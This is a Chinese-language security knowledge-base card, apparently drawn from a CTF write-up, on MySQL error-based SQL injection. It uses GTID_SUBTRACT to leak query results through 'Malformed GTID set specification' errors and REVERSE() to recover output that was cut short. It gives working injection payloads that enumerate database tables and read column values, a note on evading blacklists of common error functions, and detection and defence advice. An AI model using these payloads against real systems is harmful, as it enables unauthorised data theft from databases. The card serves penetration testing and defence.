---
id: web-generic-sqli-mysql-gtid-subtract-error-extract-reverse-truncated
title: MySQL 报错注入用 GTID_SUBTRACT((子查询),'a') 触发 Malformed GTID set specification 回显数据；回显被截断时 REVERSE() 倒序读尾部
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-gtid-subtract-error-based-injection-reverse-truncated
tags:
- web
- sqli
- mysql
- error-based
- gtid-subtract
- reverse
- injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:12+08:00'
  notes: 已对照原文及图11/12/13/14（放大图）核对：图11 hint=%27 得 MySQL 语法报错；图12 POST /api/hints 的 hint='||GTID_SUBTRACT(((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database()))),'a')# 与响应 error=Malformed GTID set specification '...' 一致；图13/14 的 REVERSE 倒序与 select(列)from(表) 紧凑写法一致（卡中多一层/少一层括号为等价写法）；dedup 仅 related 无重复。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-gtid-subtract-error-extract-reverse-truncated/
draft: false
kb_aliases:
- GTID_SUBTRACT 报错注入
- Malformed GTID set specification
- GTID_SUBTRACT error-based injection
- 报错回显截断 REVERSE 倒序
- MySQL GTID 报错带数据
---

## 一句话结论

MySQL 注入点用不了 `extractvalue`/`updatexml` 等常规报错函数时，可换 `GTID_SUBTRACT((子查询),'a')`：第一参数不是合法 GTID 集合（子查询结果必然不是）就会抛错 `Malformed GTID set specification '<参数原样>'`，把子查询结果原样带进错误信息；当错误回显或注入参数长度受限、只能看到截断前缀时，在子查询外套 `REVERSE()` 倒序输出，从回显尾部倒着还原数据（例如把被截断的目标表名捞出来）。

## 原理

- MySQL 的 `GTID_SUBTRACT(set1, set2)` 要求两个入参都是合法 GTID 集合（形如 `uuid:1-5`）。任一参数不是合法格式时报错 `Malformed GTID set specification '<传入的字符串>'` —— 错误消息把入参字符串原样拼出。若入参放的是子查询结果，子查询数据就进了错误消息，成为一个报错型注入的数据带出点。
- 注入写法：原 SQL 把 `hint` 拼在字符串位置 `hint = '$in'` 时，用 `'` 闭合后接 `||GTID_SUBTRACT((select ...),'a')#`：
  - `'' || GTID_SUBTRACT(...)`：MySQL 默认 `||` 是逻辑 OR（非 `PIPES_AS_CONCAT`），左侧空串为假 → 继续求值右侧函数 → 触发报错；
  - `#` 注释掉原 SQL 剩余部分；
  - 子查询结果作为 `set1`，`'a'` 作为 `set2`（非 GTID 格式，保证必错）。
- 原文完整回显形如：`{"error":"Malformed GTID set specification <子查询结果>."}`，响应 JSON 的 error 字段直接含查询数据。
- **截断与 REVERSE**：报错能输出的字符数有限，`group_concat(table_name)` 很长时后半段看不到 → 用 `REVERSE((select ...))` 让回显变成**倒序**字符串，从尾部倒着读、人工反转（原文回显 `EEeReHSSs...` 反转后得到隐藏的目标表名）。
- **参数长度受限**：注入参数本身有长度上限，取列值时把 `select 列 from 表` 写成 `select(列)from(表)` 的紧凑形式以省字符。
- 与 `extractvalue`/`updatexml` 同属“让数据库把查询结果塞进错误信息”的报错注入，只是换了一个会校验入参格式的函数当报错触发器。

## 触发条件

- 存在 SQL 注入且错误信息**回显到响应**（原文是 JSON 的 error 字段）。
- 注入点位于 SQL 表达式位置（`'` 闭合后可接 `|| 函数(...)`），且 `#` 注释可用。
- MySQL 支持 GTID 函数（MySQL 5.6+ 提供 `GTID_SUBTRACT`）。
- 注入参数长度够放子查询（不够则用 `select(..)from(..)` 精简或分次读取）。

## 利用步骤

1. 传 `'` 触发语法错误确认报错回显（响应出现 MySQL 语法错误原文）。
2. 用 GTID_SUBTRACT 带出表名：
   `hint='||GTID_SUBTRACT((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())),'a')#`
   → 错误 JSON 出现 `Malformed GTID set specification <表名列表>.`
3. 回显被截断、后段表名看不到时，倒序：
   `hint='||GTID_SUBTRACT((REVERSE((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())))),'a')#`
   → 回显倒序字符串，反转即得完整表名。
4. 用紧凑写法取目标列：
   `hint='||GTID_SUBTRACT((select(列名)from(表名)),'a')#`
   → 错误回显直接是列值。
5. 从错误响应中截取结果字段即可。

## PoC

```text
# 1) 单引号确认语法报错回显
hint='

# 2) GTID_SUBTRACT 报错带出表名
hint='||GTID_SUBTRACT((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())),'a')#

# 3) 回显截断时用 REVERSE 倒序读尾部
hint='||GTID_SUBTRACT((REVERSE((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())))),'a')#

# 4) 紧凑写法取列值（参数长度受限时）
hint='||GTID_SUBTRACT((select(列名)from(表名)),'a')#
```

响应中的错误文本：

```text
{"error":"Malformed GTID set specification <子查询返回的字符串>."}
```

## 变体与关联

- 同类报错带数据手法：`extractvalue()`/`updatexml()` 的 XPath 报错（如 `[[web-generic-sqli-aspnet-sortname-orderby-updatexml]]`）、`floor(rand(0)*2)` 主键冲突、`exp()` 溢出、`ST_LatFromGeoHash()` 等；GTID_SUBTRACT 函数名不含 `extract`/`update`，可绕过对常规报错函数的黑名单。
- 截断的通用绕法：`REVERSE()` 倒序、`substr()` 分段、`group_concat()` 配合 `limit offset` 分段。
- 若 `||` 被过滤，可在逻辑表达式上下文接 `OR GTID_SUBTRACT(...)` 等。

## 检测与防御

- 检测：SQL 日志/请求参数出现 `GTID_SUBTRACT(`、`information_schema`、`REVERSE((select`；响应体出现 `Malformed GTID set specification` 关键字。
- 防御：参数化查询/预编译；关闭数据库详细错误回显；数据库账号最小权限（避免可枚举 information_schema/跨库读）；WAF 增加 GTID 函数报错特征。
